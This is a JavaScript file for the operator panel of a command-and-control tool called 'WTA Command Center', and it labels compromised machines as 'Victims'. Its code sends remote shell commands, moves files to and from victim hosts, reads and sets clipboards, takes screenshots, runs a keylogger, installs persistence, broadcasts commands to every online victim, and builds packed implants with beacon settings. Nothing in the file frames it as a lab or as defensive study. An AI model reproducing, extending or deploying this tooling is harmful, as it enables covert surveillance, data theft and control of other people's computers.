/* WTA Command Center - operator panel logic */
'use strict';

const $ = (s) => document.querySelector(s);
const $$ = (s) => Array.from(document.querySelectorAll(s));

let TOKEN = localStorage.getItem('wta_token') || '';
let sessions = new Map();
let selected = null;
let filter = 'all';
let stream = null;
let pending = new Map();
let lateResults = new Map();
let commandCount = 0;
let termHistory = [];
let histIdx = 0;

const TITLES = {
  sessions: 'Sessions / Victims', terminal: 'Terminal', files: 'File Manager',
  screenshot: 'Screenshot', keylogger: 'Keylogger', processes: 'Processes',
  persistence: 'Persistence', broadcast: 'Broadcast', implants: 'Implant Builder',
  settings: 'Settings'
};

function esc(v) {
  return String(v == null ? '' : v).replace(/[&<>"']/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]));
}

function toast(msg, kind = '') {
  const el = document.createElement('div');
  el.className = 'toast ' + kind;
  el.textContent = msg;
  $('#toasts').appendChild(el);
  setTimeout(() => el.remove(), 4200);
}

function api(path, opts = {}) {
  const url = new URL(path, location.origin);
  url.searchParams.set('token', TOKEN);
  opts.headers = Object.assign({ 'Content-Type': 'application/json' }, opts.headers || {});
  return fetch(url, opts).then(async (r) => {
    const text = await r.text();
    let data;
    try { data = JSON.parse(text); } catch (_) { data = text; }
    if (!r.ok) throw new Error(data && data.error ? data.error : 'HTTP ' + r.status);
    return data;
  });
}

function post(path, obj) {
  return api(path, { method: 'POST', body: JSON.stringify(obj) });
}

/* ---------- auth ---------- */
$('#loginForm').addEventListener('submit', (e) => {
  e.preventDefault();
  TOKEN = $('#tokenInput').value.trim();
  api('/api/auth')
    .then(() => {
      localStorage.setItem('wta_token', TOKEN);
      $('#login').classList.add('hidden');
      $('#app').classList.remove('hidden');
      init();
    })
    .catch((err) => { $('#loginErr').textContent = 'Authentication failed: ' + err.message; });
});

$('#logoutBtn').addEventListener('click', () => {
  localStorage.removeItem('wta_token');
  TOKEN = '';
  if (stream) stream.close();
  $('#app').classList.add('hidden');
  $('#login').classList.remove('hidden');
  $('#loginErr').textContent = '';
});

/* ---------- boot ---------- */
function init() {
  connectStream();
  refreshSessions();
  updateClock();
  setInterval(updateClock, 1000);
  setInterval(() => { renderSessions(); }, 5000);
  $('#impHost').value = location.hostname || 'C2_HOST';
  if (TOKEN) {
    $('#app').classList.remove('hidden');
    $('#login').classList.add('hidden');
  }
}

function updateClock() {
  const t = new Date().toLocaleTimeString();
  $('#sideClock').textContent = t;
}

function connectStream() {
  if (stream) stream.close();
  stream = new EventSource('/api/events?token=' + encodeURIComponent(TOKEN));
  stream.addEventListener('session', (e) => {
    const d = JSON.parse(e.data);
    if (d.status === 'online') toast('Victim checked in: ' + (d.info && d.info.hostname ? d.info.hostname : d.id), 'ok');
    refreshSessions();
  });
  stream.addEventListener('result', (e) => handleResult(JSON.parse(e.data)));
  stream.addEventListener('command', () => { commandCount++; updateStats(); });
  stream.addEventListener('log', () => {});
  stream.onerror = () => { /* EventSource reconnects itself */ };
}

function handleResult(r) {
  const p = pending.get(r.id);
  if (p) { pending.delete(r.id); p(r); }
  else {
    lateResults.set(r.id, r);
    if (lateResults.size > 200) lateResults.delete(lateResults.keys().next().value);
  }
  updateStats();
}

/* ---------- sessions ---------- */
function refreshSessions() {
  api('/api/sessions').then((d) => {
    (d.sessions || []).forEach((s) => sessions.set(s.id, s));
    renderSessions();
    updateStats();
  }).catch((err) => toast(err.message, 'err'));
}

function ago(ts) {
  if (!ts) return '—';
  const s = Math.max(0, Math.floor(Date.now() / 1000 - ts));
  if (s < 5) return 'just now';
  if (s < 60) return s + 's ago';
  if (s < 3600) return Math.floor(s / 60) + 'm ago';
  if (s < 86400) return Math.floor(s / 3600) + 'h ago';
  return Math.floor(s / 86400) + 'd ago';
}

function renderSessions() {
  const all = Array.from(sessions.values());
  const q = ($('#sessionSearch').value || '').toLowerCase();
  const list = all.filter((s) => (filter === 'all' || s.status === filter) &&
    (!q || [s.hostname, s.user, s.ip, s.os, s.id].join(' ').toLowerCase().includes(q)));
  list.sort((a, b) => (a.status === 'online' ? -1 : 1) - (b.status === 'online' ? -1 : 1) || b.last_seen - a.last_seen);

  $('#sessionBody').innerHTML = list.map((s) => {
    const priv = String(s.privilege || '').toUpperCase().includes('ADMIN') || String(s.privilege).includes('ROOT') ? 'root' : 'user';
    return `<tr data-id="${esc(s.id)}" class="${selected === s.id ? 'selected' : ''}">
      <td><span class="dot ${s.status === 'online' ? 'ok' : 'off'}"></span> <span class="badge ${s.status}">${esc(s.status)}</span></td>
      <td class="host">${esc(s.hostname)}</td>
      <td>${esc(s.user)}</td>
      <td>${esc(s.os)} <span class="muted">/ ${esc(s.arch)}</span></td>
      <td>${esc(s.ip)}</td>
      <td><span class="badge ${priv}">${esc(s.privilege)}</span></td>
      <td>${ago(s.last_seen)}</td>
      <td>${s.queued || 0}</td>
      <td><button class="btn sm" data-open="${esc(s.id)}">Control →</button></td>
    </tr>`;
  }).join('');

  $('#emptySessions').classList.toggle('show', list.length === 0);
  $$('#sessionBody tr').forEach((tr) => tr.addEventListener('click', (e) => {
    if (e.target.dataset.open || e.target.closest('[data-open]')) return;
    selectSession(tr.dataset.id);
  }));
  $$('[data-open]').forEach((b) => b.addEventListener('click', () => { selectSession(b.dataset.open); goto('terminal'); }));
  if (selected && sessions.has(selected)) renderDetail(sessions.get(selected));
}

function updateStats() {
  const all = Array.from(sessions.values());
  const online = all.filter((s) => s.status === 'online').length;
  $('#stOnline').textContent = online;
  $('#stOffline').textContent = all.length - online;
  $('#stTotal').textContent = all.length;
  $('#stCommands').textContent = commandCount;
  $('#topOnline').textContent = online;
  $('#topTotal').textContent = all.length;
  $('#navCount').textContent = all.length;
}

function selectSession(id) {
  selected = id;
  const s = sessions.get(id);
  renderSessions();
  if (!s) return;
  renderDetail(s);
  ['termTarget', 'fileTarget', 'shotTarget', 'keyTarget', 'procTarget', 'persistTarget'].forEach((k) => { $('#' + k).textContent = s.hostname + ' (' + s.id.slice(0, 12) + ')'; });
  $('#termPrompt').textContent = 'wta@' + s.hostname + ':~$';
  $('#termTitle').textContent = s.user + '@' + s.hostname + ':~';
  toast('Selected ' + s.hostname, 'ok');
}

function renderDetail(s) {
  $('#detailHost').textContent = s.hostname + '  ·  ' + s.id;
  $('#detailStatus').className = 'badge ' + s.status;
  $('#detailStatus').textContent = s.status;
  const fields = [
    ['USER', s.user], ['DOMAIN', s.domain], ['OS', s.os], ['ARCH', s.arch],
    ['IP ADDRESS', s.ip], ['PRIVILEGE', s.privilege], ['AV PRODUCT', s.av],
    ['WORKING DIR', s.pwd], ['PID', s.pid], ['LAST SEEN', ago(s.last_seen)], ['QUEUED', s.queued || 0]
  ];
  $('#detailGrid').innerHTML = fields.map(([k, v]) => `<div><small>${esc(k)}</small><b>${esc(v)}</b></div>`).join('');
}

/* ---------- navigation ---------- */
function goto(view) {
  $$('.nav-item').forEach((n) => n.classList.toggle('active', n.dataset.view === view));
  $$('.view').forEach((v) => v.classList.toggle('active', v.id === 'view-' + view));
  $('#crumbView').textContent = TITLES[view] || view;
  $('#viewTitle').textContent = TITLES[view] || view;
}

$$('[data-goto]').forEach((b) => b.addEventListener('click', () => goto(b.dataset.goto)));
$$('.nav-item').forEach((b) => b.addEventListener('click', () => goto(b.dataset.view)));
$$('#quickActions [data-action]').forEach((b) => b.addEventListener('click', () => {
  const a = b.dataset.action;
  if (a === 'remove') { removeSelected(); return; }
  goto(a);
  if (a === 'screenshot') captureShot();
  if (a === 'files') listFiles();
}));

/* ---------- command dispatch ---------- */
function sendCommand(type, arg = '', sid = selected) {
  if (!sid) { toast('Select a victim first', 'err'); return Promise.resolve(null); }
  return post('/api/session/' + encodeURIComponent(sid) + '/command', { type, arg }).then((r) => {
    commandCount++; updateStats();
    const early = lateResults.get(r.id);
    if (early) { lateResults.delete(r.id); return early; }
    return new Promise((resolve) => pending.set(r.id, resolve));
  }).catch((err) => { toast(err.message, 'err'); return null; });
}

/* ---------- terminal ---------- */
function termLine(text, cls = '') {
  const d = document.createElement('div');
  d.className = 'term-line ' + cls;
  d.textContent = text;
  $('#termBody').appendChild(d);
  $('#termBody').scrollTop = $('#termBody').scrollHeight;
}

function runTerm() {
  const input = $('#termInput');
  const cmd = input.value;
  if (!cmd) return;
  input.value = '';
  termHistory.push(cmd); histIdx = termHistory.length;
  termLine(($('#termPrompt').textContent || 'wta$') + ' ' + cmd, 'cmd');
  if (cmd.trim() === 'clear') { $('#termBody').innerHTML = ''; return; }
  if (cmd.trim() === 'help') {
    termLine('shell <cmd> | sysinfo | download <path> | upload <path><US><b64> | screenshot | keylog start|stop|dump | ps | kill <pid> | persist | unpersist | sleep <s> | jitter <s> | ping | exit');
    return;
  }
  sendCommand('shell', cmd).then((r) => {
    if (!r) return;
    termLine(r.data || '(no output)', r.ok ? 'ok' : 'err');
    if (r.queued) termLine('[queued for next check-in]', 'muted');
  });
}

$('#termSend').addEventListener('click', runTerm);
$('#termInput').addEventListener('keydown', (e) => {
  if (e.key === 'Enter') runTerm();
  else if (e.key === 'ArrowUp') { e.preventDefault(); histIdx = Math.max(0, histIdx - 1); $('#termInput').value = termHistory[histIdx] || ''; }
  else if (e.key === 'ArrowDown') { e.preventDefault(); histIdx = Math.min(termHistory.length, histIdx + 1); $('#termInput').value = termHistory[histIdx] || ''; }
  else if (e.ctrlKey && e.key === 'c') { termLine('^C', 'muted'); $('#termInput').value = ''; }
});
$('#termClear').addEventListener('click', () => { $('#termBody').innerHTML = ''; });
$('#termQuick').addEventListener('click', () => {
  ['whoami', 'hostname', 'ipconfig', 'systeminfo | findstr /B /C:"OS"', 'netstat -ano | findstr ESTABLISHED'].forEach((c) => termLine('  ' + c, 'muted'));
});

/* ---------- files ---------- */
function isWindows() {
  const s = sessions.get(selected);
  return s && /windows/i.test(s.os || '');
}
function listFiles() {
  const p = $('#filePath').value.trim() || '.';
  $('#fileOut').textContent = 'listing ' + p + ' …';
  sendCommand('list', p).then((r) => {
    if (!r) return;
    if (!r.ok) { $('#fileOut').textContent = r.data; return; }
    try {
      const items = JSON.parse(r.data);
      const rows = (Array.isArray(items) ? items : [items]).map((x) =>
        '<tr><td>' + (x.isDir ? '[DIR]' : '') + ' ' + esc(x.name) + '</td><td>' +
        esc(x.size) + '</td><td>' + esc(x.modified) + '</td></tr>').join('');
      $('#fileOut').innerHTML = '<table class="mini"><thead><tr><th>NAME</th><th>SIZE</th><th>MODIFIED</th></tr></thead><tbody>' + rows + '</tbody></table>';
    } catch (err) { $('#fileOut').textContent = r.data; }
  });
}
$('#fileList').addEventListener('click', listFiles);
$('#fileDownloadBtn').addEventListener('click', () => {
  const p = $('#downloadSrc').value.trim();
  if (!p) return toast('Enter a remote path', 'err');
  $('#fileOut').textContent = 'downloading ' + p + ' …';
  sendCommand('download', p).then((r) => {
    if (!r) return;
    if (!r.ok) { $('#fileOut').textContent = r.data; return; }
    const bytes = Uint8Array.from(atob(r.data), (c) => c.charCodeAt(0));
    const a = document.createElement('a');
    a.href = URL.createObjectURL(new Blob([bytes]));
    a.download = r.filename || 'download.bin';
    a.click();
    setTimeout(() => URL.revokeObjectURL(a.href), 5000);
    $('#fileOut').textContent = 'downloaded ' + r.filename + ' (' + bytes.length + ' bytes)';
  });
});
$('#fileUploadBtn').addEventListener('click', () => {
  const f = $('#fileUpload').files[0];
  const dest = $('#uploadDest').value.trim();
  if (!f || !dest) return toast('Choose a file and a destination path', 'err');
  const rd = new FileReader();
  rd.onload = () => {
    const b64 = String(rd.result).split(',')[1];
    sendCommand('upload', dest + '\x1f' + b64).then((r) => { if (r) { $('#fileOut').textContent = r.data; toast(r.data, r.ok ? 'ok' : 'err'); } });
  };
  rd.readAsDataURL(f);
});

function clipOperation(op) {
  let arg = op;
  if (op === 'set') {
    const v = $('#clipValue').value;
    arg = btoa(String.fromCharCode.apply(null, new TextEncoder().encode(v)));
  }
  sendCommand('clipboard', arg).then((r) => { if (r) $('#clipOut').textContent = r.data; });
}
$('#clipGet').addEventListener('click', () => clipOperation('get'));
$('#clipSet').addEventListener('click', () => clipOperation('set'));

/* ---------- screenshot ---------- */
function captureShot() {
  if (!selected) return toast('Select a victim first', 'err');
  $('#shotPlaceholder').textContent = 'capturing…';
  sendCommand('screenshot').then((r) => {
    if (!r) return;
    if (!r.ok) { $('#shotPlaceholder').textContent = r.data; return; }
    const url = 'data:image/png;base64,' + r.data;
    $('#shotImg').src = url;
    $('#shotImg').classList.remove('hidden');
    $('#shotPlaceholder').classList.add('hidden');
    $('#shotDownload').href = url;
    $('#shotDownload').classList.remove('hidden');
  });
}
$('#shotBtn').addEventListener('click', captureShot);

/* ---------- keylogger ---------- */
function keyAction(arg) {
  sendCommand('keylog', arg).then((r) => {
    if (!r) return;
    if (arg === 'dump') $('#keyOut').textContent = r.data || '(empty)';
    else { $('#keyOut').textContent = r.data; toast(r.data, r.ok ? 'ok' : 'err'); }
  });
}
$('#keyStart').addEventListener('click', () => keyAction('start'));
$('#keyStop').addEventListener('click', () => keyAction('stop'));
$('#keyDump').addEventListener('click', () => keyAction('dump'));

/* ---------- processes ---------- */
function listProcesses() {
  $('#procOut').textContent = 'fetching processes…';
  sendCommand('ps').then((r) => { if (r) $('#procOut').textContent = r.data; });
}
$('#procRefresh').addEventListener('click', listProcesses);
$('#procKill').addEventListener('click', () => {
  const pid = $('#killPid').value.trim();
  if (!pid) return toast('Enter a PID', 'err');
  sendCommand('kill', pid).then((r) => { if (r) { $('#procOut').textContent = r.data; toast(r.data, r.ok ? 'ok' : 'err'); } });
});

/* ---------- persistence ---------- */
$('#persistInstall').addEventListener('click', () => sendCommand('persist').then((r) => { if (r) $('#persistOut').textContent = r.data; }));
$('#persistRemove').addEventListener('click', () => sendCommand('unpersist').then((r) => { if (r) $('#persistOut').textContent = r.data; }));
$('#selfDestruct').addEventListener('click', () => sendCommand('selfdestruct').then((r) => {
  if (r) { $('#persistOut').textContent = r.data; toast(r.data, 'ok'); setTimeout(refreshSessions, 2000); }
}));

/* ---------- broadcast ---------- */
function broadcast(cmd) {
  if (!cmd) return toast('Enter a command', 'err');
  $('#bcOut').textContent = 'dispatching to all online victims…';
  post('/api/broadcast', { type: 'shell', arg: cmd }).then((r) => {
    $('#bcOut').textContent = 'dispatched ' + (r.targets || []).length + ' command(s):\n' +
      (r.targets || []).map((t) => '  ' + t.session + ' -> ' + t.id).join('\n');
    toast('Broadcast sent to ' + (r.targets || []).length + ' victims', 'ok');
  }).catch((e) => toast(e.message, 'err'));
}
$('#bcSend').addEventListener('click', () => broadcast($('#bcInput').value.trim()));
$('#bcInput').addEventListener('keydown', (e) => { if (e.key === 'Enter') broadcast($('#bcInput').value.trim()); });
$$('[data-bc]').forEach((b) => b.addEventListener('click', () => { $('#bcInput').value = b.dataset.bc; broadcast(b.dataset.bc); }));

/* ---------- implant builder ---------- */
function implantUrl() {
  const p = new URL('/api/implant', location.origin);
  p.searchParams.set('host', $('#impHost').value.trim() || 'C2_HOST');
  p.searchParams.set('port', $('#impPort').value.trim() || '8443');
  p.searchParams.set('interval', $('#impInterval').value.trim() || '5');
  p.searchParams.set('jitter', $('#impJitter').value.trim() || '2');
  p.searchParams.set('transport', $('#impTransport').value);
  p.searchParams.set('pack', $('#impPack').checked ? '1' : '0');
  p.searchParams.set('token', TOKEN);
  return p.toString();
}
$('#impGenerate').addEventListener('click', () => { location.href = implantUrl(); toast('Implant generated', 'ok'); });
$('#impCopy').addEventListener('click', () => {
  navigator.clipboard.writeText(implantUrl()).then(() => toast('Download URL copied', 'ok')).catch(() => toast('Copy failed', 'err'));
});

/* ---------- settings ---------- */
function health() {
  api('/api/health').then((d) => { $('#settingsHealth').textContent = JSON.stringify(d, null, 2); }).catch((e) => { $('#settingsHealth').textContent = e.message; });
}
$('#tokenSave').addEventListener('click', () => {
  const t = $('#newToken').value.trim();
  if (!t) return toast('Enter a token', 'err');
  post('/api/token', { token: t }).then(() => {
    TOKEN = t; localStorage.setItem('wta_token', t);
    toast('Token updated', 'ok'); connectStream(); health();
  }).catch((e) => toast(e.message, 'err'));
});
$('#tokenClear').addEventListener('click', () => { localStorage.removeItem('wta_token'); location.reload(); });

/* ---------- misc ---------- */
$('#impTransport').addEventListener('change', () => {
  $('#impPort').value = $('#impTransport').value === 'http' ? '443' : '8443';
});
$('#refreshBtn').addEventListener('click', refreshSessions);
$('#sessionSearch').addEventListener('input', renderSessions);
$$('.chip[data-filter]').forEach((c) => c.addEventListener('click', () => {
  $$('.chip[data-filter]').forEach((x) => x.classList.remove('active'));
  c.classList.add('active'); filter = c.dataset.filter; renderSessions();
}));

function removeSelected() {
  if (!selected) return toast('Select a victim first', 'err');
  const id = selected;
  api('/api/session/' + encodeURIComponent(id), { method: 'DELETE' }).then(() => {
    sessions.delete(id); selected = null; renderSessions(); updateStats();
    toast('Session ' + id + ' removed', 'ok');
  }).catch((e) => toast(e.message, 'err'));
}

/* auto-init when token already present */
if (TOKEN) {
  api('/api/auth')
    .then(() => { $('#login').classList.add('hidden'); $('#app').classList.remove('hidden'); init(); })
    .catch(() => { $('#app').classList.add('hidden'); $('#login').classList.remove('hidden'); });
} else {
  $('#app').classList.add('hidden');
  $('#login').classList.remove('hidden');
}
